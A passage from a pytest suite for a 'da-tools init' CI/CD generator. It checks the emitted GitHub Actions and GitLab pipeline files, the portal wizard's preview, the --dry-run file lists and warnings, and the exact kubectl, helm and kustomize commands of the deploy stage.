                f"job {name!r} deploys to {env!r} and rule entry {entry!r} is "
                f"`when: {entry.get('when')!r}`, not `manual`, and it needs no "
                "manual deploy job. That deploys automatically on every "
                "matching pipeline; the GitHub sibling requires an explicit "
                "workflow_dispatch."
            )


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_ci_selection_controls_which_artifacts_exist(generated, ci, deploy) -> None:
    """``--ci`` must gate the artifact trees, in both directions.

    Checked over the whole directory, not just the one expected filename: a
    dispatch bug that wrote a *differently named* workflow would slip past a
    single ``exists()`` call.
    """
    root = generated[(ci, deploy)]
    gh_files = sorted(p.name for p in (root / ".github" / "workflows").glob("*")
                      ) if (root / ".github" / "workflows").is_dir() else []
    gl_files = sorted(p.name for p in (root / ".gitlab-ci.d").glob("*")
                      ) if (root / ".gitlab-ci.d").is_dir() else []

    if ci in _EMITS_GITHUB:
        assert gh_files == [_GH_WORKFLOW.name], f"--ci {ci} emitted {gh_files}"
    else:
        assert gh_files == [], (
            f"--ci {ci} must not emit GitHub Actions files, got {gh_files}"
        )

    if ci in _EMITS_GITLAB:
        assert gl_files == [_GL_PIPELINE.name], f"--ci {ci} emitted {gl_files}"
        # #1357 — and the root shell that makes the above reachable. Checked
        # here as well as in its own test because THIS test is the one that
        # owns the both-directions property: a dispatch bug that emitted the
        # root shell under `--ci github` would leave GitLab loading a pipeline
        # that includes a file which does not exist, i.e. a hard pipeline
        # error on a customer who never asked for GitLab.
        assert (root / _GL_ROOT_SHELL).is_file(), (
            f"--ci {ci} wrote {_GL_PIPELINE.as_posix()} but no root "
            f"{_GL_ROOT_SHELL.as_posix()}. GitLab auto-loads that path only, "
            "so the pipeline is inert again (#1357)."
        )
    else:
        assert gl_files == [], (
            f"--ci {ci} must not emit GitLab CI files, got {gl_files}"
        )
        assert not (root / _GL_ROOT_SHELL).exists(), (
            f"--ci {ci} must not emit a root {_GL_ROOT_SHELL.as_posix()}: it "
            "would `include:` a pipeline this selection never wrote, which "
            "GitLab reports as a pipeline configuration error."
        )


# ============================================================
# ── 4. The portal wizard's preview (a SECOND generator) ──
# ============================================================

# Same regex the real bundler uses (tools/portal/build.mjs
# stripFrontmatterPlugin): the portal's .js sources carry a YAML frontmatter
# doc-block that is not valid JavaScript, so it must be removed before node can
# load the module. Line count is preserved so any node stack trace still points
# at the right source line.
_FRONTMATTER_RE = re.compile(r"^---\r?\n[\s\S]*?\r?\n---\s*(?:\r?\n|$)")


def _portal_module(tmp_path: Path) -> str:
    """Materialise generators.js as a loadable ESM module; return its URI."""
    stripped = _FRONTMATTER_RE.sub(
        lambda m: "\n" * m.group(0).count("\n"),
        _PORTAL_GENERATORS.read_text(encoding="utf-8"),
        count=1,
    )
    assert "cicdGenerateGitHubActionsPreview" in stripped
    assert not stripped.lstrip().startswith("---"), "frontmatter strip failed"

    module = tmp_path / "generators.mjs"
    module.write_text(stripped, encoding="utf-8")
    # json.dumps, not repr: a Python repr yields single-quoted strings and a
    # Windows file URI is full of characters worth not hand-quoting.
    return json.dumps(module.as_uri())


def _call_portal(tmp_path: Path, fn: str, config: dict) -> str:
    """Evaluate one exported generator against ``config`` and return stdout."""
    driver = (
        f"import {{ {fn} }} from {_portal_module(tmp_path)};\n"
        f"const out = {fn}({json.dumps(config)});\n"
        f"process.stdout.write(typeof out === 'string' "
        f"? out : JSON.stringify(out));\n"
    )
    proc = _run([_NODE, "--input-type=module", "-e", driver])
    assert proc.returncode == 0, (
        f"could not evaluate the portal generator {fn}:\n"
        f"{proc.stdout}\n{proc.stderr}"
    )
    return proc.stdout


def _load_portal_preview(tmp_path: Path, deploy: str) -> str:
    return _call_portal(
        tmp_path,
        "cicdGenerateGitHubActionsPreview",
        {"deploy": deploy, "tenants": [], "packs": []},
    )


@_needs_node
@_needs_actionlint
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_portal_preview_workflow_passes_actionlint(tmp_path, deploy) -> None:
    """The wizard shows this YAML to the user as a copy-me sample.

    ⛔ Honest framing: this leg PINS THE STATUS QUO. All three deploy branches
    already passed actionlint before this test existed — the portal preview
    never had the #1347 defect, because its ``apply:`` is written inline at the
    right indentation instead of being spliced in from a second template. What
    it buys is that the *other* generator can no longer regress unnoticed, and
    that the two generators' divergence (issue #1351) is measurable rather than
    assumed.

    The deploy values come from the CLI parser on purpose: the wizard is a UI
    over the same `da-tools init` flags, so a new CLI deploy method that the
    wizard has not learned about should surface here.
    """
    workflow = _load_portal_preview(tmp_path, deploy)
    out = tmp_path / f"portal-preview-{deploy}.yaml"
    out.write_text(workflow, encoding="utf-8")

    proc = _run([_ACTIONLINT, "-shellcheck=", "-pyflakes=", str(out)])
    assert proc.returncode == 0, (
        f"actionlint rejected the portal CI/CD wizard preview for "
        f"deploy={deploy}:\n{proc.stdout}\n{proc.stderr}"
    )


@_needs_node
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_portal_preview_top_level_shape(tmp_path, deploy) -> None:
    """Binary-free counterpart of the test above (see the YAML-1.1 `on:` note)."""
    workflow = yaml.safe_load(_load_portal_preview(tmp_path, deploy))
    # `env:` is here since #1351 ruling (a): the preview declares DA_TOOLS_IMAGE
    # / CONFIG_DIR / MONITORING_NS the way the artifact does. Section 7 holds
    # the whole file equal; this is the binary-free floor of the same claim.
    assert set(workflow) == {"name", True, "env", "jobs", "permissions"}, (
        f"unexpected top-level keys in the portal preview for deploy={deploy}: "
        f"{sorted(map(str, workflow))}"
    )
    assert set(workflow["jobs"]) == {"validate", "generate", "apply"}
    # ⛔ The ACTION SET is pinned — with versions, and against the CLI's own
    # derived list — by the contract call below, not by a second assertion here.
    # The one that used to sit here read `["actions/checkout"] * 3`: it was the
    # status quo of a preview that posted no PR comment, and its message told
    # the reader to "add the scope AND update this pin together". #1351's
    # follow-up did exactly that (the preview now runs the artifact's steps,
    # including the sticky comment, and the `generate` job carries the
    # `pull-requests: write` its comment step needs), which is why the pin is
    # gone rather than edited: an expectation written per leg is the mechanism
    # that kept the divergence green.
    # ⛔ The SAME contract the CLI artifact is held to, via the shared helper —
    # job-level overrides, dead inputs, and the deploy job's `environment:`.
    # Grading only the CLI leg is what let both of this PR's own fixes be
    # re-shipped from this generator with the suite green.
    # ⛔ The CLI's OWN expectations, not a portal-shaped copy of them. The
    # preview claims to be the file `da-tools init` writes, so the triggers, the
    # action set and "does a custom-rule lint run" are read off that claim.
    # Passing a second set here is what let the two legs drift while both stayed
    # green (#1351).
    _assert_github_deploy_contract(
        workflow, f"portal preview (deploy={deploy})", {"contents": "read"},
        _cli_gh_triggers(deploy),
        _cli_gh_uses(deploy),
        expects_lint=True,
    )


@_needs_node
@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_portal_preview_job_event_gating(tmp_path, deploy) -> None:
    """The preview carried the #1356 `needs:` defect too — this holds the fix.

    Unlike the column-0 indentation bug (which the preview never had, because
    its ``apply:`` is written inline), the ``needs: [validate, generate]`` +
    ``workflow_dispatch`` combination was present in BOTH generators. So this
    leg is not status-quo pinning: it is the second half of an actual fix, and
    it keeps the two hand-written copies from re-diverging on this axis while
    #1351 is open.
    """
    _assert_job_event_reachability(
        yaml.safe_load(_load_portal_preview(tmp_path, deploy)),
        f"portal CI/CD wizard preview (deploy={deploy})",
        _GH_JOB_EVENTS,
        _GH_JOB_NEEDS,
    )


@_needs_node
def test_portal_preview_actually_varies_with_the_deploy_choice(tmp_path) -> None:
    """⛔ Anti-vacuity floor for the `deploy` axis of the three tests above.

    The CLI matrix got a floor
    (``test_matrix_matches_the_independent_hand_written_floor``); this axis did
    not, and it needs one for the same reason.
    Every preview test is parametrized over ``DEPLOY_CHOICES``, so all three
    report N cases and read like N-way coverage — but nothing checked the three
    cases were DIFFERENT. If the preview generator stops reading
    ``config.deploy`` (a rename, a typo, a refactor of the config shape), all
    three branches fall through to the ``argocd`` else and the suite runs the
    same YAML three times, still green.

    Measured before this existed: renaming ``config.deploy`` to
    ``config.deployMethod`` in generators.js left the suite green, unchanged.

    Pairwise distinctness is the assertion because it needs no knowledge of what
    each branch should contain — it only requires that the choice reached the
    output at all, which is exactly the property the parametrize claims.
    """
    previews = {d: _load_portal_preview(tmp_path, d) for d in DEPLOY_CHOICES}
    assert len(DEPLOY_CHOICES) >= 2, (
        f"DEPLOY_CHOICES is {DEPLOY_CHOICES!r} — with fewer than two options "
        "this floor cannot measure anything and the axis is not coverage."
    )
    collisions = [
        (a, b)
        for i, a in enumerate(DEPLOY_CHOICES)
        for b in DEPLOY_CHOICES[i + 1:]
        if previews[a] == previews[b]
    ]
    assert not collisions, (
        f"the portal preview is byte-identical for deploy choice(s) "
        f"{collisions} — the wizard stopped reading `config.deploy`, so every "
        "preview test above is now running the same case N times while "
        "reporting N-way coverage. Check "
        # ⛔ The path stays in ONE literal. Split across the implicit-concatenation
        # boundary it was invisible to `git grep <the whole path>` (#1394), so a
        # rename sweep found the other, contiguous mention in this same file and
        # left this one pointing at a file that no longer existed. #1373 verbatim.
        "tools/portal/src/interactive/tools/cicd-setup-wizard/utils/generators.js"
        " (cicdGenerateGitHubActionsPreview)."
    )


# ============================================================
# ── 5. "Which files do you get?" — the third claim surface ──
# ============================================================
#
# The workflow YAML is not the only thing these two generators promise. Both
# also answer "what will `da-tools init` put in my repo?" — the CLI through its
# --dry-run preview, the wizard through the ASCII tree on its summary step. Two
# hand-written answers to a question a third piece of code (run_init) actually
# decides, which is the shape that produced #1351 in the first place.

# Independent of everything under test: written from the four unconditional
# `_write_file` calls in run_init, not derived from _preview_files or from the
# portal. A floor taken from either side would be satisfied by both sides
# collapsing to empty together.
_ALWAYS_WRITTEN = frozenset({
    "conf.d/_defaults.yaml",
    ".pre-commit-config.da.yaml",
    ".da-init.yaml",
})


def _files_written(root: Path) -> set[str]:
    """The artifact itself — walk the tree, do not ask the tool what it did."""
    return {
        p.relative_to(root).as_posix() for p in root.rglob("*") if p.is_file()
    }


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_dry_run_preview_matches_what_run_init_writes(
    tmp_path, ci, deploy,
) -> None:
    """``--dry-run`` must list exactly the files the real run writes.

    Equality, not containment: an over-promise (a path previewed but never
    created) is the same defect as an under-promise, pointed the other way.
    (This used to carry a ``gitops`` axis: GitOps Native Mode wrote two files
    ``_preview_files`` once forgot. That mode is refused since #1349.)

    ⛔ The preview is taken BEFORE the write, and that ordering is now
    load-bearing rather than incidental. Since #1357 one artifact — the root
    ``.gitlab-ci.yml`` — is conditional on the target REPO rather than on the
    flags, so ``_preview_files`` reads the filesystem. Calling it after
    ``run_init`` (which is what this test used to do) asks it about a directory
    the write already changed, and it answers correctly about the wrong world.
    ``main()`` exits inside ``--dry-run`` and never reaches the writer, so
    before-the-write is also the real call order.

    The ``brownfield`` phase covers the case no flag can express: a repo that
    already has a root ``.gitlab-ci.yml``. The preview must not promise a file
    the writer is going to refuse to touch.
    """
    config = {
        "ci": ci,
        "deploy": deploy,
        "rule_packs": ["mariadb"],
        "tenants": ["db-a"],
        "namespace": "monitoring",
        "da_tools_image": "ghcr.io/vencil/da-tools:latest",
    }

    for phase in ("greenfield", "brownfield"):
        target = tmp_path / phase
        target.mkdir()
        preexisting: set[str] = set()
        if phase == "brownfield":
            (target / ".gitlab-ci.yml").write_text(
                "stages: [build]\n", encoding="utf-8", newline="\n",
            )
            preexisting = {".gitlab-ci.yml"}

        basep = PurePosixPath(target.as_posix())
        preview = {
            str(PurePosixPath(p).relative_to(basep))
            for p in _init_plan._preview_files(config, str(target))
        }
        _init_generate.run_init(config, str(target))
        # The customer's own file is not something init claims to write, so it
        # is excluded from the comparison rather than from the test — that it
        # survives untouched is asserted directly in
        # `test_gitlab_root_shell_wires_the_pipeline`.
        actual = _files_written(target) - preexisting

        assert _ALWAYS_WRITTEN <= actual, (
            f"run_init wrote {sorted(actual)} for --ci {ci} --deploy {deploy} "
            f"({phase}); the files every run is supposed to produce are "
            "missing, so comparing it against the preview would compare two "
            "empties."
        )
        assert preview == actual, (
            f"`da-tools init --ci {ci} --deploy {deploy}` ({phase}) previews "
            f"a different file set than it "
            f"writes.\n"
            f"  previewed but never created: {sorted(preview - actual)}\n"
            f"  created but never previewed: {sorted(actual - preview)}\n"
            "Fix _preview_files to follow run_init — never the reverse."
        )


# ── `--dry-run`'s two WARNINGS, which nothing looked at ───────────────────
#
# ⛔ `grep -rn "_handle_dry_run" tests/` returned zero hits. The test above
# is the only thing that exercises the dry-run path at all, and it compares
# FILE SETS — it never captures stdout, so both of the function's warning
# legs could be deleted whole and the suite stayed green.
#
# They are not cosmetic. `--dry-run` exits before `_print_summary`, which is
# the only place the manual-wiring instruction lives, so on a repo where the
# GitLab leg will be inert the ONLY signal a dry run can give is these lines.
# An absent filename is not a signal: the reader has no way to learn that the
# file they did not see listed is the one that makes the rest of them run.
#
# ⚠️ The negative half is the load-bearing half, and it is the one that was
# actually wrong once: warning UNCONDITIONALLY told a customer with a
# correctly wired split-pipeline repo that their config would not be loaded,
# and promised a remedy the real run never prints — from the flag whose
# entire job is "what will this do to my repo".
_DRYRUN_MARKERS = {
    # locale: (subdirectory warning, brownfield-GitLab warning)
    "en": ("not the repository root", "this tool will not modify it"),
    "zh": ("不是 repo 根目錄", "本工具不會修改它"),
}


def test_dry_run_marker_table_covers_both_locales() -> None:
    """⛔ Anti-vacuity for the axis below: dropping a locale must be RED."""
    assert set(_DRYRUN_MARKERS) == {"en", "zh"}, sorted(_DRYRUN_MARKERS)


def _dry_run_output(config: dict, target: Path, capsys) -> str:
    with pytest.raises(SystemExit) as exc:
        _init_dry_run._handle_dry_run(config, str(target))
    assert exc.value.code == 0, exc.value.code
    return capsys.readouterr().out


def _config(**over) -> dict:
    base = {
        "ci": "both",
        "deploy": "kustomize",
        "rule_packs": ["mariadb"],
        "tenants": ["db-a"],
        "namespace": "monitoring",
        "da_tools_image": "ghcr.io/vencil/da-tools:latest",
    }
    base.update(over)
    return base


@pytest.mark.parametrize("lang", sorted(_DRYRUN_MARKERS))
@pytest.mark.parametrize("ci", CI_CHOICES)
def test_dry_run_warns_that_a_subdirectory_target_is_not_loaded(
    lang, ci, tmp_path, capsys, monkeypatch,
) -> None:
    """`-o alerting/` inside a work-tree: the warning must be there.

    `_gitlab_root_shell_status` reads `<output_dir>/.gitlab-ci.yml`, so with
    `-o sub/` it reports `create` and the second leg stays silent — while the
    REAL run warns. The flag whose job is "what will this do to my repo" must
    not be the one that hides it.
    """
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    subdir_marker, brownfield_marker = _DRYRUN_MARKERS[lang]
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    sub = repo / "alerting"
    sub.mkdir()

    out = _dry_run_output(_config(ci=ci), sub, capsys)

    assert subdir_marker in out, (
        f"--dry-run into `alerting/` (--ci {ci}) said nothing about the "
        f"output directory not being the repository root.\n{out}")
    assert "alerting" in out, f"the warning never names the subdirectory\n{out}"
    assert brownfield_marker not in out, (
        "the subdirectory case was reported as the brownfield-root case; "
        f"there is no root pipeline here at all.\n{out}")


@pytest.mark.parametrize("lang", sorted(_DRYRUN_MARKERS))
def test_dry_run_does_not_warn_about_a_correctly_wired_subdirectory(
    lang, tmp_path, capsys, monkeypatch,
) -> None:
    """⛔ The negative half. A split-pipeline repo that ALREADY includes us
    must not be told its config will not be loaded — and must not be promised
    a remedy the real run does not print.

    `--ci gitlab`, deliberately: GitHub is UNCONDITIONALLY unfinished in a
    subdirectory (its workflow must be moved and there is no `include:`
    indirection), so `github`/`both` warn here correctly and only the GitLab
    leg can be rescued from the root.

    ⛔ This used to also assert TOTAL silence (`"⚠️" not in out`), and that
    half was pinning a defect. The ninth blind review measured it: being
    wired is not being done. The generated CONTENTS are still written
    relative to the repository root, so every path filter in them misses the
    real files — the pipeline loads, creates no jobs, and goes green having
    validated nothing. The real run says so explicitly ("otherwise no job is
    ever created"); `--dry-run` said nothing at all, from the one flag whose
    entire job is "what will this do to my repo".

    The property that actually matters is preserved and sharpened: the
    warning must not be the WRONG one. It must not claim the config is
    unloaded (that is the unwired leg's message), and it must name the real
    remaining work.
    """
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    subdir_marker, _ = _DRYRUN_MARKERS[lang]
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    sub = repo / "alerting"
    sub.mkdir()
    (repo / _GL_ROOT_SHELL).write_text(
        f"include:\n  - local: alerting/{_GL_PIPELINE.as_posix()}\n",
        encoding="utf-8", newline="\n")

    out = _dry_run_output(_config(ci="gitlab"), sub, capsys)

    assert subdir_marker not in out, (
        "a correctly wired split-pipeline repo was told by --dry-run that "
        "its config would not be loaded. That is the UNWIRED leg's message; "
        f"here the include is already in place.\n{out}")
    assert "⚠️" in out, (
        "--dry-run said nothing at all about a subdirectory install whose "
        "generated path filters are still repo-root-relative. Wired is not "
        "done: the pipeline loads, creates no jobs, and stays green having "
        f"validated nothing (#1357's shape from the wired branch).\n{out}")
    # ⛔ Deliberately NOT re-pinning the wording here. This file used to also
    # assert the literal "prefix"/"前綴", which made ONE prose rewrite cost
    # three reds across two files — and the three messages contradicted each
    # other and the output ("the step was not printed" when it was). The
    # wording is pinned in exactly one place,
    # `test_init_project.py::_DRYRUN_WIRED_MARKERS`, whose companion
    # `test_the_summary_phrases_still_exist_in_the_tool` turns a rename into a
    # single red that says which constant to update. What THIS test owns is
    # the property the other file cannot see: that the wired leg does not
    # borrow the UNWIRED leg's message (asserted above) while still saying
    # something.


@pytest.mark.parametrize("lang", sorted(_DRYRUN_MARKERS))
@pytest.mark.parametrize("ci", ["gitlab", "both"])
def test_dry_run_warns_that_an_existing_root_pipeline_is_left_untouched(
    lang, ci, tmp_path, capsys, monkeypatch,
) -> None:
    """Brownfield at the repository root — the second warning leg.

    The customer's own root `.gitlab-ci.yml` is never rewritten, so the
    generated pipeline stays inert until they wire it in by hand. Without
    this line a dry run over the shape `da-tools init` is documented as
    meeting reports a plain file list and nothing else.
    """
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    subdir_marker, brownfield_marker = _DRYRUN_MARKERS[lang]
    target = tmp_path / "brownfield"
    target.mkdir()
    (target / _GL_ROOT_SHELL).write_text(
        "stages: [build]\nbuild:\n  script: [echo hi]\n",
        encoding="utf-8", newline="\n")

    out = _dry_run_output(_config(ci=ci), target, capsys)

    assert brownfield_marker in out, (
        f"--dry-run over a repo that already has a root "
        f"{_GL_ROOT_SHELL.as_posix()} (--ci {ci}) never said the tool will "
        f"not touch it, so nothing told the reader the GitLab leg stays "
        f"inert until they hand-edit.\n{out}")
    assert subdir_marker not in out, (
        f"the root-level brownfield case was reported as a subdirectory "
        f"case.\n{out}")


@pytest.mark.parametrize("lang", sorted(_DRYRUN_MARKERS))
@pytest.mark.parametrize("ci", CI_CHOICES)
def test_dry_run_is_silent_when_there_is_nothing_to_warn_about(
    lang, ci, tmp_path, capsys, monkeypatch,
) -> None:
    """⛔ Anti-vacuity for both legs at once: a greenfield run at the
    repository root has no unfinished wiring, so neither warning may fire.

    Without this, "print both warnings unconditionally" satisfies the two
    positive tests above — and that is the mutation the production code was
    changed to remove.
    """
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    target = tmp_path / "greenfield"
    target.mkdir()

    out = _dry_run_output(_config(ci=ci), target, capsys)

    assert "⚠️" not in out, (
        f"--ci {ci} into a greenfield root warned about wiring that is not "
        f"missing.\n{out}")


def _normalized_commands(text: str) -> list[str]:
    """Shell text → one normalized command per entry (continuations folded)."""
    folded = re.sub(r"\\\s*\n\s*", " ", text)
    out = []
    for line in _strip_shell_comments(folded).splitlines():
        collapsed = " ".join(line.split())
        if collapsed:
            out.append(collapsed)
    return out


# ⛔ EXACT pin, and unlike most pins in this file it is NOT derived from a second
# source — the apply stage's body has no independent oracle to check it against.
# That makes listing the commands the correct trade-off here rather than a lapse
# into enumeration: the property being protected is "nobody edits the production
# apply path without saying so", and equality is what makes a deletion speak.
#
# Both legs are pinned because the guard that was missing here was missing on
# BOTH: measured, deleting `kubectl apply --dry-run=server` (and its echo) from
# the GitHub kustomize branch left the suite green, and the GitLab branch carries the
# same dry-run with no assertion either. The old per-branch tests used
# `'kustomize build' in yaml_str`, so a whole branch vanishing turned red while
# anything INSIDE a branch could be rewritten freely.
# #4477: the probe that refuses a chart unable to mount the shards, before
# any is written — the same lines under either deploy.
def _gh_chart_probe(ns_var: str) -> list[str]:
    """#4570: the same lines but for the namespace variable: kustomize reads
    it from da-render.yaml into DA_RENDER_NAMESPACE, helm keeps MONITORING_NS."""
    return [line.replace('"$MONITORING_NS"', f'"${ns_var}"') for line in _GH_CHART_PROBE]


_GH_CHART_PROBE: list[str] = [
    f'rendered="$(helm template threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -n "$MONITORING_NS" --set \'thresholdConfig.configMaps={{da-probe-shard}}\')" || {{',
    f'echo "::error::could not render chart oci://ghcr.io/vencil/charts/threshold-exporter {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} to check it mounts thresholdConfig.configMaps; see the helm error above."',
    'exit 1',
    '}',
    'case "$rendered" in',
    '*da-probe-shard*) ;;',
    f'*) echo "::error::chart oci://ghcr.io/vencil/charts/threshold-exporter {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} does not mount thresholdConfig.configMaps, so it would deploy no tenant config. Pin a threshold-exporter chart that includes issue 4477 in the --version of the helm lines, or re-run da-tools init with a matching da-tools release."',
    'exit 1 ;;',
    'esac',
]

# #4570: what a kustomize apply reads the namespace and out-dir from — the
# render config, never a value written into the workflow.
_GH_READ_RENDER: list[str] = [
    'err="$(mktemp)"',
    'rc=0',
    'ns=$(docker run --rm --user "$(id -u):$(id -g)" -e DA_LANG=en -v "${{ github.workspace }}:/src:ro" -w /src ${{ env.DA_TOOLS_IMAGE }} guard confd-split --render-config "da-render.yaml" --print namespace 2>"$err") || rc=$?',
    'cat "$err" >&2',
    'if [ "$rc" -eq 2 ] && grep -q -F -- "flag provided but not defined: -render-config" "$err"; then',
    'echo "::error::DA_TOOLS_IMAGE ($DA_TOOLS_IMAGE) is too old for this repository: its da-guard has no confd-split --render-config, so it cannot read da-render.yaml (issue 4570). Pin a da-tools release that includes issue 4570 in DA_TOOLS_IMAGE, or re-run da-tools init with the same da-tools version as the image."',
    'exit 1',
    'fi',
    # #5097: the image reads the file but not its custom_alert_rules.
    'if [ "$rc" -eq 2 ] && grep -q -F -- \'unknown key "custom_alert_rules"\' "$err"; then',
    'echo "::error::DA_TOOLS_IMAGE ($DA_TOOLS_IMAGE) is too old for this repository: its da-guard does not know custom_alert_rules, which da-render.yaml sets (issue 5097). Pin a da-tools release that includes issue 5097 in DA_TOOLS_IMAGE, or re-run da-tools init with the same da-tools version as the image."',
    'exit 1',
    'fi',
    '[ "$rc" -eq 0 ] || exit "$rc"',
    'rendered=$(docker run --rm --user "$(id -u):$(id -g)" -v "${{ github.workspace }}:/src:ro" -w /src ${{ env.DA_TOOLS_IMAGE }} guard confd-split --render-config "da-render.yaml" --print out_dir) || exit 1',
    # A leftover MONITORING_NS naming another namespace is refused by name.
    'if [ -n "${MONITORING_NS:-}" ] && [ "$MONITORING_NS" != "$ns" ]; then',
    'echo "::error::MONITORING_NS is set to $MONITORING_NS, but da-render.yaml names the namespace $ns, and that file alone decides it (issue 4570). Remove the MONITORING_NS setting (an env:/variables: entry left in this pipeline file, or a GitLab project, group or pipeline variable), or change namespace in da-render.yaml and re-render."',
    'exit 1',
    'fi',
    'echo "DA_RENDER_NAMESPACE=$ns" >> "$GITHUB_ENV"',
    'echo "DA_RENDERED_DIR=$rendered" >> "$GITHUB_ENV"',
]

# #4570: a GitLab kustomize job that needs `render-config`'s report refuses to
# run without it (an empty `-n` deploys into the runner context's namespace),
# and refuses a leftover MONITORING_NS that disagrees: a dotenv report ranks
# below project variables, hence the report's own name, DA_RENDER_NAMESPACE.
_GL_REQUIRE_RENDER: list[str] = [
    'if [ -z "${DA_RENDER_NAMESPACE:-}" ] || [ -z "${DA_RENDERED_DIR:-}" ]; then',
    'echo "ERROR: DA_RENDER_NAMESPACE or DA_RENDERED_DIR is not set: they come from the render-config job, which reads da-render.yaml (issue 4570). Run this job in a pipeline where render-config ran and passed." >&2',
    'exit 1',
    'fi',
    'if [ -n "${MONITORING_NS:-}" ] && [ "$MONITORING_NS" != "$DA_RENDER_NAMESPACE" ]; then',
    'echo "ERROR: MONITORING_NS is set to $MONITORING_NS, but da-render.yaml names the namespace $DA_RENDER_NAMESPACE, and that file alone decides it (issue 4570). Remove the MONITORING_NS setting (an env:/variables: entry left in this pipeline file, or a GitLab project, group or pipeline variable), or change namespace in da-render.yaml and re-render." >&2',
    'exit 1',
    'fi',
]

# #4570: the dry run before the real apply, every object at once under
# `-n "$DA_RENDER_NAMESPACE"`: kubectl refuses an object whose own namespace
# differs, so nothing is applied outside the namespace the chart mounts from.
_KUST_DRY_RUN = 'kubectl apply --server-side --force-conflicts --dry-run=server -n "$DA_RENDER_NAMESPACE" -f /tmp/manifests.yaml'

# apply-shards reads only the namespace from render-config's report.
_GL_REQUIRE_RENDER_NS: list[str] = [
    'if [ -z "${DA_RENDER_NAMESPACE:-}" ]; then',
    'echo "ERROR: DA_RENDER_NAMESPACE is not set: it comes from the render-config job, which reads da-render.yaml (issue 4570). Run this job in a pipeline where render-config ran and passed." >&2',
    *_GL_REQUIRE_RENDER[2:],
]



def _rules_flag_too_old(prefix: str, tail: str = "") -> list[str]:
    """#5097: the answer to an image without --custom-alert-rules (helm legs)."""
    return [
        'if [ "$rc" -eq 2 ] && grep -q -F -- "flag provided but not defined: -custom-alert-rules" "$err"; then',
        f'echo "{prefix}DA_TOOLS_IMAGE ($DA_TOOLS_IMAGE) is too old for this deploy: its da-guard has no confd-split --custom-alert-rules, so the rules of the custom alerts in CONFIG_DIR would not ship (issue 5097). Pin a da-tools release that includes issue 5097 in DA_TOOLS_IMAGE, or re-run da-tools init with the same da-tools version as the image."{tail}',
        'exit 1',
        'fi',
    ]


_EXPECTED_GH_APPLY: dict[str, list[str]] = {
    "kustomize": [
        # #4477 (ADR-207): the committed shards (the prod overlay), then the
        # chart told their names. No `--load-restrictor` (the base lists a
        # file inside it) and no Prometheus restart (the exporter reloads).
        # #4570: the namespace and the out-dir first, from da-render.yaml
        # (the out-dir a fixed convention, printed by `--print out_dir`).
        *_GH_READ_RENDER,
        *_gh_chart_probe("DA_RENDER_NAMESPACE"),
        'kustomize build "kustomize/overlays/prod" > /tmp/manifests.yaml',
        _KUST_DRY_RUN,
        'kubectl apply --server-side --force-conflicts -n "$DA_RENDER_NAMESPACE" -f /tmp/manifests.yaml',
        f'helm upgrade --install threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -f "environments/prod/values.yaml" -f "$DA_RENDERED_DIR/values.yaml" -n "$DA_RENDER_NAMESPACE" --wait --timeout 5m',
    ],
    "helm": [
        # #4477: split conf.d into shards, refuse a chart that cannot mount
        # them, apply them server-side, then helm with the list they wrote.
        'mkdir -p ".build/threshold-config"',
        'err="$(mktemp)"',
        'rc=0',
        'docker run --rm --user "$(id -u):$(id -g)" -e DA_LANG=en -v "${{ github.workspace }}/${{ env.CONFIG_DIR }}:/data/conf.d:ro" -v "${{ github.workspace }}/.build/threshold-config:/data/out" ${{ env.DA_TOOLS_IMAGE }} guard confd-split --config-dir /data/conf.d --out-dir /data/out --namespace ${{ env.MONITORING_NS }} --custom-alert-rules configmap 2>"$err" || rc=$?',
        'cat "$err" >&2',
        'if [ "$rc" -eq 2 ] && grep -q -F -- "unknown guard subcommand \'confd-split\'" "$err"; then',
        'echo "::error::DA_TOOLS_IMAGE ($DA_TOOLS_IMAGE) is too old for this deploy: its da-guard has no confd-split, so it cannot turn CONFIG_DIR into the ConfigMaps the chart mounts (issue 4477). Pin a da-tools release that includes issue 4477 in DA_TOOLS_IMAGE, or re-run da-tools init with the same da-tools version as the image."',
        'exit 1',
        'fi',
        *_rules_flag_too_old("::error::"),
        'exit "$rc"',
        *_GH_CHART_PROBE,
        'kubectl apply --server-side --force-conflicts --dry-run=server -f ".build/threshold-config/configmaps.yaml" -f ".build/threshold-config/custom-alert-rules.yaml"',
        'kubectl apply --server-side --force-conflicts -f ".build/threshold-config/configmaps.yaml" -f ".build/threshold-config/custom-alert-rules.yaml"',
        f'helm upgrade --install threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -f "environments/prod/values.yaml" -f ".build/threshold-config/values.yaml" -n ${{{{ env.MONITORING_NS }}}} --wait --timeout 5m',
    ],
}

# job name -> commands, for every job in the `apply` stage.
_EXPECTED_GL_APPLY: dict[str, dict[str, list[str]]] = {
    "kustomize": {
        # #4477: the shards are committed, so no split job; the chart probe,
        # the shards (the prod overlay), then the chart told their names.
        "apply-shards": [
            # #4570: render-config's report is required here too (the -n).
            *_GL_REQUIRE_RENDER_NS,
            # `kubectl kustomize`: the shard image ships kubectl only.
            'kubectl kustomize "kustomize/overlays/prod" > /tmp/manifests.yaml',
            _KUST_DRY_RUN,
            'kubectl apply --server-side --force-conflicts -n "$DA_RENDER_NAMESPACE" -f /tmp/manifests.yaml',
        ],
        # "check-chart": the helm leg's after _GL_REQUIRE_RENDER, set below.
        "apply": [
            *_GL_REQUIRE_RENDER,
            f'helm upgrade --install threshold-exporter oci://ghcr.io/vencil/charts/threshold-exporter --version {_init_pins.THRESHOLD_EXPORTER_CHART_VERSION} -f "environments/prod/values.yaml" -f "$DA_RENDERED_DIR/values.yaml" -n "$DA_RENDER_NAMESPACE" --wait --timeout 5m',
